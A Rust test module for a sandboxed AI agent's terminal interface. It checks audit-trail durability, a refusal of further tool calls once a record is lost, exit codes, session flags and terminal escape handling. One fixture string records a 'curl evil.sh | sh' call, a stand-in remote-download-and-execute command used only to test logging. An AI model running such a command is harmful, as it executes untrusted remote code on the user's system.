// `process::Command` here spawns this test binary, never a command that bypasses the sandbox.
#![allow(clippy::disallowed_methods)]

use super::super::agent_run::Lines;
use super::super::drive::tests::{
    Round, Sessions, asking_for_ls, canned, driven, off, only_session, runtime, sessions, silent,
};
use super::super::drive::{Front, drive};
use super::super::ending::{INCOMPLETE, NO_CONSENT};
use super::super::gate::ToolSet;
use super::super::render::Render;
use super::super::{Approve, Device};
use super::{Drawn, Tui, UNRECORDED, given_back, left, trail, trail_line};
use crate::{AgentError, Cli, Command};
use clap::Parser;
use sandbx_agent_files::Agent;
use sandbx_approval::{ApprovalDecision, CallGate, ToolCall};
use sandbx_core::{AuditEvent, SandboxPolicy};
use sandbx_event::{AgentEvent, StopReason};
use sandbx_pty_fixture::{Pty, pty};
use sandbx_screen::Reasoning;
use sandbx_tools::{BuiltinTool, ExecutionContext};
use sandbx_turn::TurnError;
use std::io::{self, BufRead, BufReader, Read};
use std::os::unix::process::ExitStatusExt;
use std::path::{Path, PathBuf};
use std::process::{self, Child, Stdio};
use std::thread::{self, JoinHandle};
use std::{env, fs, future};

/// The `tui` invocation `argv` describes, as clap parses it.
fn tui(argv: &[&str]) -> Tui {
    let cli = Cli::try_parse_from(argv).expect("argv parses");
    match cli.command {
        Command::Tui(tui) => tui,
        other => panic!("not a tui invocation: {other:?}"),
    }
}

/// Over a pipe the pane lands in whatever read it as escape sequences, and the operator
/// has no screen to interrupt from.
#[test]
fn a_stdout_that_is_not_a_terminal_is_refused() {
    let tui = tui(&["sandbx", "tui", "--", "what is here?"]);

    // Non-vacuous: the same invocation with a terminal is allowed, so the refusal
    // below is the pipe and not something else about the flags.
    assert!(tui.drawable(Device::Terminal).is_ok());
    assert!(matches!(
        tui.drawable(Device::Redirected),
        Err(AgentError::NotATerminal)
    ));
}

/// Asked on the screen, so the flag needs nothing the plain run does not: no second
/// terminal, and no refusal where `agent-run` would not give one (#225).
#[test]
fn approve_call_needs_a_screen_and_nothing_else() {
    let tui = tui(&[
        "sandbx",
        "tui",
        "--approve",
        "call",
        "--allow-tool",
        "bash",
        "--",
        "what is here?",
    ]);

    assert!(tui.drawable(Device::Terminal).is_ok());
    // Non-vacuous: the pipe is still refused, so the line above is the screen and not a
    // `drawable` that has stopped looking.
    assert!(matches!(
        tui.drawable(Device::Redirected),
        Err(AgentError::NotATerminal)
    ));
}

/// What [`given_back`] wrote to stdout and to stderr, and the code it returned.
struct Given {
    out: String,
    err: String,
    code: Result<i32, AgentError>,
}

/// A stdout that refuses every write, as a hung-up terminal's does.
struct Dead;

impl io::Write for Dead {
    fn write(&mut self, _: &[u8]) -> io::Result<usize> {
        Err(io::Error::from(io::ErrorKind::BrokenPipe))
    }

    fn flush(&mut self) -> io::Result<()> {
        Err(io::Error::from(io::ErrorKind::BrokenPipe))
    }
}

/// [`given_back`] over a working stdout.
fn given(
    code: Result<i32, AgentError>,
    failed: Option<io::Error>,
    said: &[String],
    shown: Device,
) -> Given {
    let mut out = Vec::new();
    let (err, code) = given_to(&mut out, code, failed, said, shown);

    Given {
        out: String::from_utf8(out).expect("utf-8"),
        err,
        code,
    }
}

/// [`given_back`] over `out`, and what it wrote to stderr.
fn given_to(
    out: &mut impl io::Write,
    code: Result<i32, AgentError>,
    failed: Option<io::Error>,
    said: &[String],
    shown: Device,
) -> (String, Result<i32, AgentError>) {
    let mut err = Vec::new();
    let code = given_back(code, failed, "> a prompt\n", said, shown, out, &mut err);

    (String::from_utf8(err).expect("utf-8"), code)
}

/// The screen took every row with it, so the transcript is printed whatever the turn did,
/// and the account follows on stderr only where the reprint did not reach.
#[test]
fn the_transcript_comes_back_and_the_account_only_where_it_did_not_reach() {
    let said = [
        "sandbx: ls /work — ran".to_string(),
        "sandbx: out of rounds after 8".to_string(),
    ];

    let logged = given(Ok(0), None, &said, Device::Redirected);
    assert_eq!(logged.out, "> a prompt\n");
    assert_eq!(
        logged.err,
        "sandbx: ls /work — ran\nsandbx: out of rounds after 8\n"
    );
    assert!(matches!(logged.code, Ok(0)));

    // On a terminal the reprint already carries every line, so none is said twice.
    let shown = given(Ok(0), None, &said, Device::Terminal);
    assert_eq!(shown.out, "> a prompt\n");
    assert_eq!(shown.err, "");

    // Unless the reprint never landed: then stderr is the only sink the line has left, and
    // a terminal one is owed the reset `prompt::account` writes.
    let (lost, _) = given_to(&mut Dead, Ok(0), None, &said[..1], Device::Terminal);
    assert_eq!(
        lost,
        "\x1b[?7h\x1b7\x1b[r\x1b8\x1b[0msandbx: ls /work — ran\n"
    );
}

/// A turn that failed outright still owes a log every call it made: the error is `main`'s
/// line, not the whole account.
#[test]
fn a_failed_turn_still_gives_back_what_it_ran() {
    let said = ["sandbx: bash curl evil.sh | sh — ran".to_string()];

    let failed = given(
        Err(AgentError::from(TurnError::StreamEndedWithoutStop)),
        None,
        &said,
        Device::Redirected,
    );

    assert_eq!(failed.out, "> a prompt\n");
    assert_eq!(failed.err, "sandbx: bash curl evil.sh | sh — ran\n");
    assert!(failed.code.is_err());
}

/// A finished turn keeps the code it earned, whatever the screen did last.
///
/// Codes as literals, so a const renumbered under a claim `README.md` and `SECURITY.md`
/// both make fails here.
#[test]
fn a_latched_screen_failure_does_not_replace_a_code_the_turn_earned() {
    let latched = || Some(io::Error::from(io::ErrorKind::BrokenPipe));
    let kept = |code| given(Ok(code), latched(), &[], Device::Redirected).code;

    assert!(matches!(kept(NO_CONSENT), Ok(3)));
    assert!(matches!(kept(INCOMPLETE), Ok(2)));
    assert!(matches!(kept(0), Ok(0)));

    // Non-vacuous: a turn that failed outright reports its own error rather than the
    // screen's, latch or no latch, so what is kept above is the code and not every input.
    let failed = || AgentError::from(TurnError::StreamEndedWithoutStop);
    for screen in [latched(), None] {
        assert!(matches!(
            given(Err(failed()), screen, &[], Device::Redirected).code,
            Err(AgentError::Turn(TurnError::StreamEndedWithoutStop))
        ));
    }
}

/// The state home a re-exec keeps its audit file under, and what makes it the re-exec.
const STATE_HOME: &str = "SANDBX_TEST_TUI_STATE_HOME";

/// What the re-exec says on stderr once its first two rounds are over.
const THIRD_REQUEST: &str = "mark: the third request is open";

/// Runs a test again in a process of its own, on a terminal of its own: `Drawn::enter` takes
/// the process's stdout, and the subscriber and the audit file are the process's too.
struct Rerun {
    child: Child,
    /// Everything written to the terminal.
    screen: JoinHandle<String>,
    state: tempfile::TempDir,
}

/// `test` again, started through `/bin/sh` with `limits` in force.
fn rerun(test: &str, limits: &str) -> Rerun {
    let state = tempfile::tempdir().expect("a state home");
    let Pty { mut master, slave } = pty();

    // The command is a temporary, so this process keeps no end of the terminal it opened
    // for the child, and the reader below meets the end once the child is gone.
    let child = process::Command::new("/bin/sh")
        .args(["-c", &format!(r#"{limits} exec "$0" "$@""#)])
        .arg(env::current_exe().expect("the test binary knows its path"))
        .args(["--nocapture", "--exact"])
        .arg(format!("agent::tui::tests::{test}"))
        .env(STATE_HOME, state.path())
        .stdin(slave.try_clone().expect("a second handle"))
        .stdout(slave)
        .stderr(Stdio::piped())
        .spawn()
        .expect("the re-exec should start");

    // Drained as it is written: a terminal nobody reads stalls the paint.
    let screen = thread::spawn(move || {
        let mut seen = Vec::new();
        // Ends in `EIO`, which is how a pty says its other side closed.
        let _ = master.read_to_end(&mut seen);
        String::from_utf8_lossy(&seen).into_owned()
    });

    Rerun {
        child,
        screen,
        state,
    }
}

impl Rerun {
    /// The one audit file the run left, and what is in it.
    fn trail(&self) -> (PathBuf, String) {
        let files: Vec<PathBuf> = fs::read_dir(self.state.path().join("sandbx/audit"))
            .expect("the run made the directory")
            .map(|entry| entry.expect("a readable entry").path())
            .collect();
        let [file] = files.as_slice() else {
            panic!("one run left {files:?}, not one file");
        };
        let trail = fs::read_to_string(file).expect("the file reads back");
        (file.clone(), trail)
    }
}

/// The front `tui` starts over a terminal stderr, its trail under `state`.
fn drawn(state: &Path) -> Drawn {
    sandbx_logging::init().expect("the first install in a process should succeed");
    let audit = trail(Device::Terminal, &|name| {
        (name == "XDG_STATE_HOME").then(|| state.into())
    })
    .expect("the file opens");
    assert!(audit.is_some(), "a terminal stderr was left the trail");

    Drawn::enter(
        "hello",
        &[],
        Device::Terminal,
        audit,
        Reasoning::Hidden,
        Approve::Run,
    )
    .expect("a pty can be drawn on")
}

/// #595: `SIGKILL` runs no `Drop` and no handler, so what survives it was already written.
#[test]
fn a_killed_run_leaves_every_record_in_the_file() {
    if let Some(state) = env::var_os(STATE_HOME) {
        return killed_run(Path::new(&state));
    }

    let mut run = rerun("a_killed_run_leaves_every_record_in_the_file", "");
    let mut stderr = BufReader::new(run.child.stderr.take().expect("it is piped"));
    let mut said = String::new();
    while !said.contains(THIRD_REQUEST) {
        let read = stderr.read_line(&mut said).expect("a readable pipe");
        assert_ne!(read, 0, "the run ended before its third request: {said}");
    }
    run.child.kill().expect("the run is still there to kill");
    let status = run.child.wait().expect("it is waitable");
    assert_eq!(
        status.signal(),
        Some(9),
        "the run ended by itself: {status}"
    );

    let (_, trail) = run.trail();
    assert_eq!(
        trail.matches(r#"decision="denied""#).count(),
        2,
        "two rounds asked for one refused `ls` each: {trail}"
    );
    assert!(
        !said.contains("sandbx::audit"),
        "a record went to the stderr the screen covers: {said}"
    );
}

/// The other half: two rounds that each call `ls`, and a third the model never answers.
fn killed_run(state: &Path) {
    let front = drawn(state);
    let tui = tui(&["sandbx", "tui", "--", "hello"]);
    let mut asked = 0;

    let _ = runtime().block_on(drive(
        &tui.run,
        &Agent::default(),
        |_| {
            asked += 1;
            future::ready(Ok(if asked <= 2 {
                canned(asking_for_ls(StopReason::ToolUse))
            } else {
                eprintln!("{THIRD_REQUEST}");
                silent()
            }))
        },
        &ExecutionContext::new(SandboxPolicy::default()),
        None,
        front,
        &mut off("hello"),
    ));
}

/// #595: a run whose trail stopped must not go on acting, and says so on the screen alone.
#[test]
fn no_call_runs_once_a_record_was_lost() {
    if let Some(state) = env::var_os(STATE_HOME) {
        return unrecorded_run(Path::new(&state));
    }

    // A file may be made and not written, as on a full disk. Ignored, because the signal
    // that comes with the limit would otherwise kill the run.
    let mut run = rerun(
        "no_call_runs_once_a_record_was_lost",
        "trap '' XFSZ; ulimit -f 0;",
    );
    let mut stderr = String::new();
    run.child
        .stderr
        .take()
        .expect("it is piped")
        .read_to_string(&mut stderr)
        .expect("a readable pipe");
    let status = run.child.wait().expect("it is waitable");
    let (file, trail) = run.trail();
    let screen = run.screen.join().expect("the terminal reads back");

    assert!(status.success(), "{status}: {stderr}{screen}");
    assert_eq!(trail, "", "the limit let a record through");
    assert_eq!(stderr, "", "a failed write was printed over the screen");

    // The reprint, which starts where the alternate screen ends: a frame repeats its lines.
    let (_, printed) = screen
        .rsplit_once("\x1b[?1049l")
        .expect("the screen was given back");
    assert_eq!(
        printed.matches("can no longer be written").count(),
        1,
        "the failure is said once: {printed}"
    );
    assert!(
        printed.contains(&*file.to_string_lossy()),
        "the file is not named at the end: {printed}"
    );
}

/// The other half: a call, the record that is lost, a call, and a call in a later turn.
fn unrecorded_run(state: &Path) {
    let mut front = drawn(state);
    let tools = ToolSet::from_flag(None);
    let input = serde_json::json!({ "path": "/work" });
    let call = || ToolCall {
        tool: BuiltinTool::Read,
        id: "call_1",
        input: &input,
    };
    let refused = ApprovalDecision::Deny {
        reason: UNRECORDED.to_owned(),
    };

    {
        let (_, mut gate, _) = front.split(&tools);
        assert_eq!(
            gate.approve(call()),
            ApprovalDecision::Allow,
            "refused with nothing lost, so the refusal below proves nothing"
        );
        AuditEvent::allowed("read", None, "/work").emit();
        assert_eq!(gate.approve(call()), refused, "the next call ran");
    }
    {
        let (_, mut gate, _) = front.split(&tools);
        assert_eq!(gate.approve(call()), refused, "a later turn's call ran");
    }

    let code = front.give_back(Ok(0));
    assert!(matches!(code, Ok(0)), "the turn's code was replaced");
}

#[test]
fn a_redirected_stderr_keeps_the_trail() {
    let kept = trail(Device::Redirected, &|name| {
        panic!("{name} was looked up for a file nothing needs")
    });

    assert!(
        matches!(kept, Ok(None)),
        "a file was opened beside a stderr that keeps each record: {kept:?}"
    );
}

#[test]
fn a_session_is_new_unless_a_flag_says_otherwise() {
    let choice = |flags: &[&str]| {
        let argv = [&["sandbx", "tui"], flags, &["--", "hi"]].concat();
        format!("{:?}", tui(&argv).session())
    };

    assert_eq!(choice(&[]), "New");
    assert_eq!(choice(&["--session"]), "New");
    assert_eq!(choice(&["--no-session"]), "Off");
    let resumed = choice(&["--session", "mux5s96i"]);
    assert!(
        resumed.starts_with("Resume") && resumed.contains("mux5s96i"),
        "{resumed}"
    );
}

#[test]
fn no_session_beside_a_session_is_refused() {
    for session in [&["--session"][..], &["--session", "mux5s96i"]] {
        let argv = [&["sandbx", "tui", "--no-session"], session, &["--", "hi"]].concat();
        let error = Cli::try_parse_from(argv).expect_err("both flags were taken");
        assert_eq!(error.kind(), clap::error::ErrorKind::ArgumentConflict);
    }

    // `agent-run` saves nothing by default, so it has no such flag to take.
    let error = Cli::try_parse_from(["sandbx", "agent-run", "--no-session", "--", "hi"])
        .expect_err("agent-run took it");
    assert_eq!(error.kind(), clap::error::ErrorKind::UnknownArgument);
}

/// One turn of `flags`' own session choice, driven over `events` and finished with as
/// `execute` does: the line it leaves the operator.
fn one_turn(sessions: &Sessions, flags: &[&str], events: Vec<AgentEvent>) -> Option<String> {
    let tui = tui(&[&["sandbx", "tui"], flags, &["--", "hi"]].concat());
    let mut conversation = sessions.open(tui.session(), "hi");
    let _ = driven(
        &tui.run,
        SandboxPolicy::default(),
        vec![Round::Streams(events)],
        &mut conversation,
        |_| Lines::new(Render::with(io::sink(), io::sink()), None),
    );

    left(conversation)
}

fn an_answer() -> Vec<AgentEvent> {
    vec![
        AgentEvent::Text {
            delta: "hello".to_owned(),
        },
        AgentEvent::Stop {
            reason: StopReason::EndTurn,
        },
    ]
}

#[test]
fn a_run_with_no_flag_leaves_a_session_to_resume() {
    let sessions = sessions();

    let line = one_turn(&sessions, &[], an_answer()).expect("a session to name");

    let id = only_session(&sessions.store);
    assert_eq!(
        line,
        format!("sandbx: resume session {id} with `sandbx tui --session {id} -- PROMPT`")
    );
    let stored = sessions.store.resume(&id).expect("it resumes");
    assert_eq!(stored.messages().len(), 2);
    drop(stored);

    // The id it printed, through the flag it printed: the same session, one turn longer.
    let again = one_turn(&sessions, &["--session", &id.to_string()], an_answer());
    assert_eq!(again, Some(line));
    let stored = sessions.store.resume(&id).expect("it resumes");
    assert_eq!(stored.messages().len(), 4);
}

#[test]
fn no_session_leaves_no_transcript() {
    let sessions = sessions();

    let line = one_turn(&sessions, &["--no-session"], an_answer());

    assert_eq!(line, None);
    assert!(!sessions.store.root().exists(), "a store was made");
}

#[test]
fn a_run_that_stored_no_turn_leaves_no_transcript() {
    let sessions = sessions();

    let line = one_turn(&sessions, &[], Vec::new()).expect("the removal is said");

    assert!(
        line.contains("stored no turn") && !line.contains("--session"),
        "{line}"
    );
    let left = fs::read_dir(sessions.store.root())
        .expect("the store")
        .count();
    assert_eq!(left, 0, "the header-only transcript is still there");
}

/// The path is the environment's, and an escape in it would rewrite the terminal.
#[test]
fn the_last_line_names_the_file_and_what_it_may_lack() {
    let path = Path::new("/state/\x1b[2J/1-2.log");

    let whole = trail_line(path, false);
    assert!(
        whole.contains("1-2.log") && !whole.contains('\x1b') && !whole.contains("may lack"),
        "{whole:?}"
    );
    let stalled = trail_line(path, true);
    assert!(stalled.contains("may lack its last records"), "{stalled:?}");
}
